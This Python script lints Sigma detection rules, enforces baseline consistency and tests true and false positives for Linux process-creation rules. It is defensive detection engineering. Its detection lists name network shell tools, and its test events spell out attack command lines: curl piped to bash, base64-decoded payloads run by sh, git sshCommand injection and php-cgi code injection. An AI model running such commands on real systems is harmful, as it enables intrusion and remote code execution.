#!/usr/bin/env python3
"""Sigma rule linter, baseline consistency enforcer, and TP/FP balance tester."""

from __future__ import annotations

import re
import sys
import uuid
from pathlib import Path
from typing import Any, Dict, List, Set

import yaml

ROOT = Path(__file__).resolve().parent.parent
RULES_DIR = ROOT / "rules"

REQUIRED_FIELDS = [
    "title",
    "id",
    "status",
    "description",
    "author",
    "date",
    "logsource",
    "detection",
    "falsepositives",
    "level",
]
VALID_STATUSES = {"experimental", "test", "stable", "deprecated", "unsupported"}
VALID_LEVELS = {"informational", "low", "medium", "high", "critical"}
FILENAME_RE = re.compile(r"^[a-z0-9_]+\.yml$")

# Strict Linux process_creation telemetry field allowlist (no ParentCommandLine)
ALLOWED_FIELDS = {"ParentImage", "CurrentDirectory", "Image", "CommandLine", "User"}
# Fast string matchers only (regex |re is explicitly forbidden for engine performance)
ALLOWED_MODIFIERS = {"", "contains", "contains|all", "startswith", "endswith"}

# Canonical child baselines enforced across Layer-1 rules (see research/docs/rule_architecture.md)
CANONICAL_BASELINES = {
    "selection_child_shells": [
        "/sh", "/bash", "/dash", "/zsh", "/ksh", "/ash", "/rbash", "/busybox",
    ],
    "selection_child_shells_cmd": [
        "/sh", "/bash", "/dash", "/zsh", "/ksh", "/ash", "/rbash", "/busybox",
    ],
    "selection_child_net_tools": [
        "/curl", "/wget", "/fetch", "/lwp-download", "/tftp", "/ftp", "/nc", "/ncat", "/netcat", "/socat",
    ],
    "selection_child_recon_tools": [
        "/whoami", "/id", "/uname", "/hostname", "/ifconfig", "/ip", "/ss", "/netstat",
    ],
    "selection_child_interpreters": [
        "/python", "/python2", "/python3", "/perl", "/ruby", "/php", "/lua",
    ],
    "selection_child_interpreters_inline": [
        "/python", "/python2", "/python3", "/perl", "/ruby", "/php", "/lua",
    ],
}
CANONICAL_INLINE_FLAGS = [" -c ", " -e ", " -r "]

# Layer-1 parent-tier rules whose parent binary sets MUST be strictly disjoint
MUTUALLY_EXCLUSIVE_PARENT_RULES = {
    "proc_creation_lnx_rce_zero_tolerance_daemon_child.yml": ["selection_parent_zero_tolerance"],
    "proc_creation_lnx_rce_webserver_susp_child.yml": ["selection_parent_webserver"],
    "proc_creation_lnx_rce_app_jvm_runtime_child.yml": ["selection_parent_jvm", "selection_parent_worker"],
}


def eval_field(event_val: str, modifier: str, pattern: Any) -> bool:
    if isinstance(pattern, list):
        if modifier == "contains|all":
            return all(str(p) in event_val for p in pattern)
        return any(eval_field(event_val, modifier, p) for p in pattern)
    p = str(pattern)
    if modifier == "":
        return event_val == p
    if modifier == "endswith":
        return event_val.endswith(p)
    if modifier == "startswith":
        return event_val.startswith(p)
    if modifier == "contains":
        return p in event_val
    raise ValueError(f"Unsupported modifier in test harness: {modifier}")


def eval_selection(sel: Dict[str, Any], event: Dict[str, str]) -> bool:
    for key, pat in sel.items():
        parts = key.split("|", 1)
        field = parts[0]
        mod = parts[1] if len(parts) > 1 else ""
        val = event.get(field, "")
        if not eval_field(val, mod, pat):
            return False
    return True


def lint_all_rules() -> Dict[str, Dict[str, Any]]:
    seen_ids: Dict[str, Path] = {}
    loaded: Dict[str, Dict[str, Any]] = {}
    errors: List[str] = []

    rule_files = sorted(RULES_DIR.rglob("*.yml"))
    if not rule_files:
        print("ERROR: No Sigma rules found under rules/", file=sys.stderr)
        sys.exit(1)

    for path in rule_files:
        fname = path.name
        if not FILENAME_RE.match(fname):
            errors.append(f"{path}: invalid filename characters")
        if not (10 <= len(fname) <= 70):
            errors.append(f"{path}: filename length {len(fname)} outside 10..70")
        if path.parent.name == "process_creation" and path.parent.parent.name == "linux":
            if not fname.startswith("proc_creation_lnx_"):
                errors.append(f"{path}: must start with proc_creation_lnx_")

        with path.open("r", encoding="utf-8") as f:
            doc = yaml.safe_load(f)

        for req in REQUIRED_FIELDS:
            if req not in doc or not doc[req]:
                errors.append(f"{path}: missing required field '{req}'")

        try:
            u = uuid.UUID(str(doc.get("id", "")))
            if u.version != 4:
                errors.append(f"{path}: UUID is not v4")
            if str(u) in seen_ids:
                errors.append(f"{path}: duplicate UUID with {seen_ids[str(u)]}")
            seen_ids[str(u)] = path
        except Exception:
            errors.append(f"{path}: invalid UUID '{doc.get('id')}'")

        if doc.get("status") not in VALID_STATUSES:
            errors.append(f"{path}: invalid status '{doc.get('status')}'")
        if doc.get("level") not in VALID_LEVELS:
            errors.append(f"{path}: invalid level '{doc.get('level')}'")

        det = doc.get("detection", {})
        if "condition" not in det:
            errors.append(f"{path}: missing detection.condition")

        for k, v in det.items():
            if k == "condition" or not isinstance(v, dict):
                continue
            for fk, fv in v.items():
                parts = fk.split("|", 1)
                base_field = parts[0]
                modifier = parts[1] if len(parts) > 1 else ""
                if base_field not in ALLOWED_FIELDS:
                    errors.append(
                        f"{path}::{k}: disallowed telemetry field '{base_field}' "
                        f"(allowed: {sorted(ALLOWED_FIELDS)})"
                    )
                if modifier not in ALLOWED_MODIFIERS:
                    errors.append(
                        f"{path}::{k}: disallowed modifier '{modifier}' on '{fk}' "
                        f"(regex |re is forbidden; allowed: {sorted(ALLOWED_MODIFIERS)})"
                    )

        loaded[fname] = doc

    if errors:
        print("LINT FAILURES:", file=sys.stderr)
        for e in errors:
            print("  -", e, file=sys.stderr)
        sys.exit(1)

    print(f"[OK] Lint passed for {len(loaded)} Sigma rule(s)")
    return loaded


def verify_architecture_invariants(rules: Dict[str, Dict[str, Any]]) -> None:
    """Enforce canonical child baselines and mutually exclusive parent tiers."""
    errors: List[str] = []

    # 1. Verify canonical child baselines match exactly with zero drift
    for fname, doc in sorted(rules.items()):
        det = doc.get("detection", {})
        for sel_name, expected_list in CANONICAL_BASELINES.items():
            if sel_name in det:
                actual = det[sel_name].get("Image|endswith", [])
                if set(actual) != set(expected_list):
                    missing = sorted(set(expected_list) - set(actual))
                    extra = sorted(set(actual) - set(expected_list))
                    errors.append(
                        f"{fname}::{sel_name} drifts from canonical baseline (missing={missing}, extra={extra})"
                    )
                if sel_name == "selection_child_interpreters_inline":
                    flags = det[sel_name].get("CommandLine|contains", [])
                    if set(flags) != set(CANONICAL_INLINE_FLAGS):
                        errors.append(f"{fname}::{sel_name} inline flags drift: {flags}")

    # 2. Verify mutually exclusive Layer-1 parent binary sets
    parent_owners: Dict[str, str] = {}
    for fname, sel_names in MUTUALLY_EXCLUSIVE_PARENT_RULES.items():
        if fname not in rules:
            errors.append(f"Missing expected Layer-1 parent tier rule: {fname}")
            continue
        det = rules[fname]["detection"]
        for sn in sel_names:
            imgs: Set[str] = set(det.get(sn, {}).get("ParentImage|endswith", []))
            for img in sorted(imgs):
                if img in parent_owners:
                    errors.append(
                        f"Parent binary overlap: '{img}' appears in both {parent_owners[img]} and {fname}"
                    )
                else:
                    parent_owners[img] = fname

    if errors:
        print("ARCHITECTURE INVARIANT FAILURES:", file=sys.stderr)
        for e in errors:
            print("  -", e, file=sys.stderr)
        sys.exit(1)

    print(
        f"[OK] Architecture invariants passed: canonical child baselines aligned & "
        f"{len(parent_owners)} Layer-1 parent daemons strictly disjoint"
    )


def run_fp_balance_tests(rules: Dict[str, Dict[str, Any]]) -> None:
    """Verify key true-positive triggers and false-positive filters."""

    def check(fname: str, label: str, event: Dict[str, str], cond_fn, expected: bool) -> None:
        det = rules[fname]["detection"]
        vals = {k: eval_selection(v, event) for k, v in det.items() if k != "condition"}
        got = bool(cond_fn(vals))
        status = "PASS" if got == expected else "FAIL"
        print(f"  [{status}] {fname} :: {label} (expected={expected}, got={got})")
        if got != expected:
            sys.exit(1)

    print("[*] Running positive / false-positive balance checks...")

    # Rule 1: Zero-tolerance daemon child
    r1 = "proc_creation_lnx_rce_zero_tolerance_daemon_child.yml"
    r1_cond = lambda v: (
        v["selection_parent_zero_tolerance"]
        and (v["selection_child_shells"] or v["selection_child_net_tools"] or v["selection_child_recon_tools"] or v["selection_child_interpreters"])
        and not (v["filter_main_pg_wal"] or v["filter_main_mysql_ha"] or v["filter_main_cups_legit"] or v["filter_main_mail_legit"])
    )
    check(r1, "TP: postgres spawns /bin/sh", {"ParentImage": "/usr/lib/postgresql/16/bin/postgres", "Image": "/bin/sh", "CommandLine": "/bin/sh -c whoami"}, r1_cond, True)
    check(r1, "TP: ImageMagick convert spawns curl", {"ParentImage": "/usr/bin/convert", "Image": "/usr/bin/curl", "CommandLine": "curl http://example.invalid/a"}, r1_cond, True)
    check(r1, "FP: postgres pgbackrest WAL archive", {"ParentImage": "/usr/lib/postgresql/16/bin/postgres", "Image": "/bin/sh", "CommandLine": "/bin/sh -c pgbackrest --stanza=main archive-push pg_wal/00001"}, r1_cond, False)
    check(r1, "FP: mariadbd Galera SST helper", {"ParentImage": "/usr/sbin/mariadbd", "Image": "/bin/bash", "CommandLine": "wsrep_sst_mariabackup --role donor"}, r1_cond, False)
    check(r1, "FP: CUPS foomatic-rip invokes pdftops", {"ParentImage": "/usr/lib/cups/filter/foomatic-rip", "Image": "/bin/sh", "CommandLine": "/bin/sh -c /usr/lib/cups/filter/pdftops"}, r1_cond, False)

    # Rule 2: Web server suspicious child
    r2 = "proc_creation_lnx_rce_webserver_susp_child.yml"
    r2_cond = lambda v: (
        (v["selection_parent_webserver"] or v["selection_parent_phpfpm"])
        and (
            v["selection_child_shells"]
            or (v["selection_child_net_tools"] and not (v["filter_main_local_healthcheck"] and not v["filter_main_healthcheck_write"]))
            or v["selection_child_recon_tools"]
            or v["selection_child_interpreters_inline"]
            or v["selection_child_sensitive_read"]
        )
        and not v["filter_main_php_mail"]
        and not v["filter_main_maintenance"]
    )
    check(r2, "TP: php-fpm8.2 spawns /bin/sh -c id", {"ParentImage": "/usr/sbin/php-fpm8.2", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id"}, r2_cond, True)
    check(r2, "TP: nginx spawns external curl", {"ParentImage": "/usr/sbin/nginx", "Image": "/usr/bin/curl", "CommandLine": "curl http://example.invalid/a -o /tmp/a"}, r2_cond, True)
    check(r2, "FP: php-fpm sendmail via sh", {"ParentImage": "/usr/sbin/php-fpm8.2", "Image": "/bin/sh", "CommandLine": "/bin/sh -c /usr/sbin/sendmail -t -i"}, r2_cond, False)
    check(r2, "FP: nginx loopback healthcheck curl", {"ParentImage": "/usr/sbin/nginx", "Image": "/usr/bin/curl", "CommandLine": "curl -fsS http://127.0.0.1:8080/health"}, r2_cond, False)

    # Rule 3: JVM & App worker child
    r3 = "proc_creation_lnx_rce_app_jvm_runtime_child.yml"
    r3_cond = lambda v: (
        (
            (v["selection_parent_jvm"] or v["selection_parent_worker"])
            and (
                (v["selection_child_net_tools"] and not (v["filter_main_local_healthcheck"] and not v["filter_main_healthcheck_write"]))
                or v["selection_child_recon_tools"]
                or v["selection_child_interpreters_inline"]
            )
        )
        or (
            v["selection_parent_jvm"]
            and (v["selection_jvm_server_cwd"] or v["selection_jvm_server_user"])
            and v["selection_child_shells"]
            and not v["filter_main_jvm_ops"]
        )
    ) and not v["filter_main_ci_user"] and not v["filter_main_ci_cwd"]
    check(r3, "TP: Tomcat cwd java spawns /bin/bash", {"ParentImage": "/usr/bin/java", "CurrentDirectory": "/opt/tomcat/webapps", "User": "tomcat", "Image": "/bin/bash", "CommandLine": "/bin/bash -c id"}, r3_cond, True)
    check(r3, "FP: Jenkins user java spawns /bin/sh", {"ParentImage": "/usr/bin/java", "CurrentDirectory": "/var/lib/jenkins/workspace", "User": "jenkins", "Image": "/bin/sh", "CommandLine": "/bin/sh -c make test"}, r3_cond, False)
    check(r3, "TP: node server spawns whoami", {"ParentImage": "/usr/bin/node", "CurrentDirectory": "/app", "User": "app", "Image": "/usr/bin/whoami", "CommandLine": "whoami"}, r3_cond, True)
    check(r3, "FP: node_modules build cwd invokes curl", {"ParentImage": "/usr/bin/node", "CurrentDirectory": "/app/node_modules/pkg", "User": "dev", "Image": "/usr/bin/curl", "CommandLine": "curl https://example.com"}, r3_cond, False)
    check(r3, "FP: gunicorn loopback healthcheck", {"ParentImage": "/usr/bin/gunicorn", "CurrentDirectory": "/app", "User": "app", "Image": "/usr/bin/curl", "CommandLine": "curl http://127.0.0.1:8000/health"}, r3_cond, False)

    # Rule 4: Decoupled web CWD and service user
    r4 = "proc_creation_lnx_rce_web_cwd_and_service_user.yml"
    r4_cond = lambda v: (
        (
            (v["selection_web_cwd"] and (v["selection_child_shells_cmd"] or (v["selection_child_net_tools"] and not (v["filter_main_local_healthcheck"] and not v["filter_main_healthcheck_write"])) or v["selection_child_recon_tools"] or v["selection_child_interpreters_inline"]))
            or (v["selection_web_user"] and ((v["selection_child_net_tools"] and not (v["filter_main_local_healthcheck"] and not v["filter_main_healthcheck_write"])) or v["selection_child_recon_tools"] or v["selection_child_interpreters_inline"]))
        )
        and not v["filter_main_admin_and_cron"]
        and not v["filter_main_deploy_ops"]
    )
    check(r4, "TP: sh -c id inside /var/www/html", {"CurrentDirectory": "/var/www/html", "ParentImage": "/usr/sbin/unknown", "Image": "/bin/sh", "CommandLine": "/bin/sh -c id", "User": "www-data"}, r4_cond, True)
    check(r4, "FP: admin sshd session in /var/www", {"CurrentDirectory": "/var/www/html", "ParentImage": "/usr/sbin/sshd", "Image": "/bin/bash", "CommandLine": "/bin/bash -c ls", "User": "root"}, r4_cond, False)
    check(r4, "FP: www-data cron running python", {"CurrentDirectory": "/tmp", "ParentImage": "/usr/sbin/cron", "Image": "/usr/bin/python3", "CommandLine": "python3 -c print(1)", "User": "www-data"}, r4_cond, False)

    # Rule 5: Supply chain & specialized app abuse
    r5 = "proc_creation_lnx_rce_supply_chain_and_app_abuse.yml"
    r5_cond = lambda v: (
        (v["selection_pkg_parent"] and ((v["selection_child_net_tools"] and not v["filter_main_pkg_legit_fetch"]) or v["selection_child_recon_tools"]))
        or (v["selection_git_img"] and v["selection_git_inject"] and v["selection_git_susp_target"])
        or (v["selection_php_img"] and v["selection_php_rce_flags"])
        or ((v["selection_service_parent"] or v["selection_service_parent_phpfpm"]) and (v["selection_os_pkgmgr"] or v["selection_cron_abuse"] or v["selection_cron_path_write"] or v["selection_dns_tls_stager"] or v["selection_openssl_client"]))
        or ((v["selection_ai_mcp_parent"] or v["selection_ai_mcp_cwd"]) and (v["selection_child_recon_tools"] or (v["selection_child_net_tools"] and not v["filter_main_local_healthcheck"])))
    )
    check(r5, "TP: npm postinstall curls external host", {"ParentImage": "/usr/bin/npm", "Image": "/usr/bin/curl", "CommandLine": "curl -s http://example.invalid/collect"}, r5_cond, True)
    check(r5, "FP: npm fetches registry.npmjs.org", {"ParentImage": "/usr/bin/npm", "Image": "/usr/bin/curl", "CommandLine": "curl -s https://registry.npmjs.org/pkg"}, r5_cond, False)
    check(r5, "TP: git core.sshCommand injection", {"Image": "/usr/bin/git", "CommandLine": "git -c core.sshCommand=sh -c id clone repo"}, r5_cond, True)
    check(r5, "TP: php-cgi allow_url_include RCE", {"Image": "/usr/bin/php-cgi", "CommandLine": "php-cgi -d allow_url_include=1 -d auto_prepend_file=php://input"}, r5_cond, True)
    check(r5, "TP: nginx spawns crontab", {"ParentImage": "/usr/sbin/nginx", "Image": "/usr/bin/crontab", "CommandLine": "crontab -e"}, r5_cond, True)
    check(r5, "TP: ollama binary spawns whoami", {"ParentImage": "/usr/local/bin/ollama", "Image": "/usr/bin/whoami", "CommandLine": "whoami"}, r5_cond, True)
    check(r5, "TP: litellm cwd spawns whoami", {"ParentImage": "/usr/bin/python3", "CurrentDirectory": "/opt/litellm", "Image": "/usr/bin/whoami", "CommandLine": "whoami"}, r5_cond, True)

    # Rule 6: Remote download pipe to shell
    r6 = "proc_creation_lnx_exec_remote_download_pipe_shell.yml"
    r6_cond = lambda v: v["selection_fetch"] and v["selection_url"] and v["selection_pipe_shell"] and not v["filter_main_local_loopback"] and not v["filter_main_checksum_pipe"]
    check(r6, "TP: remote curl piped to bash", {"Image": "/bin/sh", "CommandLine": "curl -s http://example.invalid/init.sh | bash"}, r6_cond, True)
    check(r6, "FP: loopback curl piped to sh", {"Image": "/bin/sh", "CommandLine": "curl -s http://127.0.0.1:8080/init.sh | sh"}, r6_cond, False)
    check(r6, "FP: remote curl piped to sha256sum", {"Image": "/bin/sh", "CommandLine": "curl -s https://example.com/pkg.tar.gz | sha256sum"}, r6_cond, False)

    # Rule 7: Encoded / obfuscated payload execution
    r7 = "proc_creation_lnx_exec_encoded_obfuscated_payload.yml"
    r7_cond = lambda v: (((v["selection_decode_cmd"] or v["selection_rev_cmd"]) and v["selection_pipe_to_shell"] and not v["filter_main_checksum_pipe"]) or (v["selection_child_interpreters"] and v["selection_inline_flags"] and v["selection_interp_decode"] and v["selection_interp_exec"]) or (v["selection_ifs_marker"] and v["selection_ifs_susp_cmd"])) and not v["filter_main_cloud_init"]
    check(r7, "TP: base64 -d piped to sh", {"ParentImage": "/usr/sbin/nginx", "Image": "/bin/sh", "CommandLine": "echo dGVzdA== | base64 -d | sh"}, r7_cond, True)
    check(r7, "FP: base64 -d piped to sha256sum", {"ParentImage": "/bin/bash", "Image": "/bin/sh", "CommandLine": "echo dGVzdA== | base64 -d | sha256sum"}, r7_cond, False)
    check(r7, "FP: cloud-init base64 bootstrap", {"ParentImage": "/usr/bin/cloud-init", "Image": "/bin/sh", "CommandLine": "echo dGVzdA== | base64 -d | sh"}, r7_cond, False)
    check(r7, "TP: $IFS obfuscated curl", {"Image": "/bin/sh", "CommandLine": "curl${IFS}http://example.invalid/a"}, r7_cond, True)
    check(r7, "TP: rev piped to bash", {"Image": "/bin/sh", "CommandLine": "echo hsab | rev | bash"}, r7_cond, True)

    # Rule 8: Memfd, temp staging, and ad-hoc HTTP server
    r8 = "proc_creation_lnx_exec_memfd_temp_and_staging_http.yml"
    r8_cond = lambda v: ((v["selection_memfd_exec"] or v["selection_deleted_exec"]) and not v["filter_main_benign_memfd"]) or ((v["selection_service_parent"] or v["selection_service_parent_phpfpm"]) and (v["selection_temp_exec"] or (v["selection_temp_chmod"] and v["selection_temp_path_arg"]) or v["selection_detach"]) and not v["filter_main_java_jni"]) or ((v["selection_python_http"] or v["selection_php_http"] or v["selection_ruby_http"] or v["selection_busybox_http"]) and not v["filter_main_loopback_http"])
    check(r8, "TP: memfd fileless execution", {"Image": "/memfd:stage (deleted)", "CommandLine": "/memfd:stage"}, r8_cond, True)
    check(r8, "FP: runc memfd clone", {"Image": "/memfd:runc_cloned:/proc/self/exe", "CommandLine": "runc init"}, r8_cond, False)
    check(r8, "TP: python3 -m http.server exposed", {"Image": "/usr/bin/python3", "CommandLine": "python3 -m http.server 8000"}, r8_cond, True)
    check(r8, "FP: python3 http.server loopback only", {"Image": "/usr/bin/python3", "CommandLine": "python3 -m http.server 8000 --bind 127.0.0.1"}, r8_cond, False)

    print("[OK] All positive and false-positive balance checks passed")


if __name__ == "__main__":
    loaded_rules = lint_all_rules()
    verify_architecture_invariants(loaded_rules)
    run_fp_balance_tests(loaded_rules)
